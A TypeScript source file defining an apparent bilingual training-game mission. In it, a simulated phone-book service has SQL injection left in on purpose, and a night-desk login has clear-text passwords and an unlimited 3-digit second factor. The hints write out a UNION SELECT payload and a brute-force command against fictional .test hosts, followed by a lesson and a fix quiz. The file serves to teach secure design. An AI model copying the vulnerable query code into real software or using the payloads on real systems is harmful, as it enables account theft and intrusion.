import { got } from '../steps';
import { setPhase } from '../common';
import { cookies, json, notFound, readBody, text } from '../../net/http';
import { query, SqlError, type Db } from '../../net/sql';
import type { Mission } from '../types';

const PASS = 'granite-under-us';
const CODE = '582';

export const directory: Mission = {
  id: 'directory',
  title: { en: 'Phone book', ru: 'Телефонная книга' },
  weakness: { name: { en: 'SQL injection, then an unlimited second factor', ru: 'SQL-инъекция, затем второй фактор без ограничений' }, cwe: 89 },
  chain: [
    { name: { en: 'SQL injection (UNION)', ru: 'SQL-инъекция (UNION)' }, cwe: 89 },
    { name: { en: 'Password stored in clear text', ru: 'Пароль хранится открытым текстом' }, cwe: 256 },
    { name: { en: 'No limit on attempts', ru: 'Нет ограничения на число попыток' }, cwe: 307 },
  ],
  brief: {
    en: 'The login of the night desk is solid: parameters in the query, and after the password it wants a code from the operator’s phone. The city phone book was written by somebody else, but it lives in the same database.',
    ru: 'Вход ночного пульта сделан добротно: параметры в запросе, а после пароля ещё и код с телефона оператора. Городскую телефонную книгу писал кто-то другой, но живёт она в той же базе.',
  },
  known: [
    { en: 'Phone book: {{http://book.kremen.test/search?name=stone}}', ru: 'Книга: {{http://book.kremen.test/search?name=stone}}' },
    { en: 'Desk: {{curl -d "user=me&pass=x" http://desk.kremen.test/login}}', ru: 'Пульт: {{curl -d "user=me&pass=x" http://desk.kremen.test/login}}' },
  ],
  hints: [
    {
      en: 'A quote in the search breaks it, and the error shows the query. The book returns two columns. What else can stand in them? Tables are listed in {{sqlite_master}}',
      ru: 'Кавычка ломает поиск, а ошибка показывает запрос. Книга возвращает два столбца. Что ещё можно в них положить? Список таблиц лежит в {{sqlite_master}}',
      done: got(/CREATE TABLE accounts/),
    },
    {
      en: `{{curl "http://book.kremen.test/search?name=x' UNION SELECT login, pass FROM accounts --"}} gives the passwords.`,
      ru: `{{curl "http://book.kremen.test/search?name=x' UNION SELECT login, pass FROM accounts --"}} отдаст пароли.`,
      done: got(new RegExp(PASS)),
    },
    {
      en: `One of the two accounts belongs to an operator: {{curl -d "user=g.stone&pass=${PASS}" http://desk.kremen.test/login}}`,
      ru: `Одна из двух учёток принадлежит оператору: {{curl -d "user=g.stone&pass=${PASS}" http://desk.kremen.test/login}}`,
      done: got(/Password accepted/),
    },
    {
      en: 'A code of three digits, and nobody counts the attempts: {{fuzz 000..999 curl -d "code=FUZZ" http://desk.kremen.test/code}}',
      ru: 'Код из трёх цифр, и попытки никто не считает: {{fuzz 000..999 curl -d "code=FUZZ" http://desk.kremen.test/code}}',
      done: got(/Good night/),
    },
    {
      en: '{{curl -d "signal=M-01&phase=NS" http://desk.kremen.test/phase}}',
      ru: '{{curl -d "signal=M-01&phase=NS" http://desk.kremen.test/phase}}',
    },
  ],
  route: ['N0', 'M-01', 'M-02', 'M-03', 'M-04', 'M-10', 'M-16', 'M-17', 'M-18', 'E2'],
  from: { kind: 'office', name: { en: 'Exchange', ru: 'АТС' } },
  to: { kind: 'villa', name: { en: 'Cottage', ru: 'Коттедж' } },
  seed: 2,
  lesson: {
    en: 'The desk was careful and fell anyway: a weak neighbour shared its database, and the second factor could be counted through. Two factors help only if each one holds by itself.',
    ru: 'Пульт был аккуратен и всё равно упал: слабый сосед делил с ним базу, а второй фактор можно было просто перебрать. Два фактора помогают, только если каждый держится сам.',
  },
  fix: {
    ask: { en: 'The phone book is being patched. What else has to change first?', ru: 'Телефонную книгу уже чинят. Что ещё нужно менять в первую очередь?' },
    options: [
      {
        code: `-- hide the interesting table
ALTER TABLE accounts RENAME TO t_7f3a;`,
        why: {
          en: 'sqlite_master shows the new name just as readily.',
          ru: 'sqlite_master с той же готовностью покажет новое имя.',
        },
      },
      {
        code: `code = random(100000, 999999) // six digits now`,
        why: {
          en: 'A thousand times longer, still countable: without a limit a script needs an hour or two.',
          ru: 'В тысячу раз дольше, но всё ещё перебирается: без ограничения скрипту хватит пары часов.',
        },
      },
      {
        code: `-- the book gets its own account
GRANT SELECT ON people TO book;
// desk: argon2 hashes instead of passwords,
// 5 wrong codes: the login starts over, new code`,
        ok: true,
        why: {
          en: 'Each link is cut by itself: the book cannot read accounts, a leaked hash is not a password, and the code cannot be counted through.',
          ru: 'Каждое звено разорвано отдельно: книга не прочтёт учётные записи, утёкший хеш — ещё не пароль, а код не перебрать.',
        },
      },
    ],
  },
  create: () => {
    const db: Db = {
      people: [
        { name: 'Greta Stone', room: '12, night desk' },
        { name: 'Ivo Marl', room: '3, accounts' },
        { name: 'Lena Flint', room: '7, funicular' },
      ],
      accounts: [
        { login: 'lobby', pass: 'lobby', role: 'viewer' },
        { login: 'g.stone', pass: PASS, role: 'operator' },
      ],
      sqlite_master: [
        { name: 'people', sql: 'CREATE TABLE people (name, room)' },
        { name: 'accounts', sql: 'CREATE TABLE accounts (login, pass, role)' },
      ],
    };
    let state: 'out' | 'code' | 'in' = 'out';
    return {
      hosts: {
        'book.kremen.test': (req) => {
          if (req.path !== '/search') return notFound();
          const sql = `SELECT name, room FROM people WHERE name LIKE '%${req.query.name ?? ''}%'`;
          try {
            return json(200, query(db, sql));
          } catch (e) {
            if (!(e instanceof SqlError)) throw e;
            return text(500, `Database error: ${e.message}\nQuery: ${sql}`);
          }
        },
        'desk.kremen.test': (req, ctx) => {
          if (req.path === '/') return text(200, 'Night desk. POST /login user, pass; POST /code code; POST /phase signal, phase');
          if (!['/login', '/code', '/phase'].includes(req.path)) return notFound();
          if (req.method !== 'POST') return json(405, { error: 'use POST' });
          const body = readBody(req) ?? {};
          const session = cookies(req).night;
          if (req.path === '/login') {
            const account = db.accounts.find((a) => a.login === body.user && a.pass === body.pass);
            if (!account) return text(401, 'Wrong user or password.');
            if (account.role !== 'operator') return text(403, `${account.login} may only look at the lobby screen.`);
            state = 'code';
            return text(200, 'Password accepted. A code of 3 digits has been sent to your phone.\nPOST /code code=...', {
              'set-cookie': 'night=half-1',
            });
          }
          if (req.path === '/code') {
            if (session !== 'half-1' || state === 'out') return text(401, 'Log in first.');
            if (String(body.code ?? '') !== CODE) return text(403, 'Wrong code.');
            state = 'in';
            return text(200, 'Good night, g.stone. POST /phase signal=M-01&phase=NS', { 'set-cookie': 'night=full-1' });
          }
          if (session !== 'full-1' || state !== 'in') return text(401, 'Log in first.');
          return setPhase(ctx, String(body.signal ?? ''), body.phase);
        },
      },
    };
  },
};
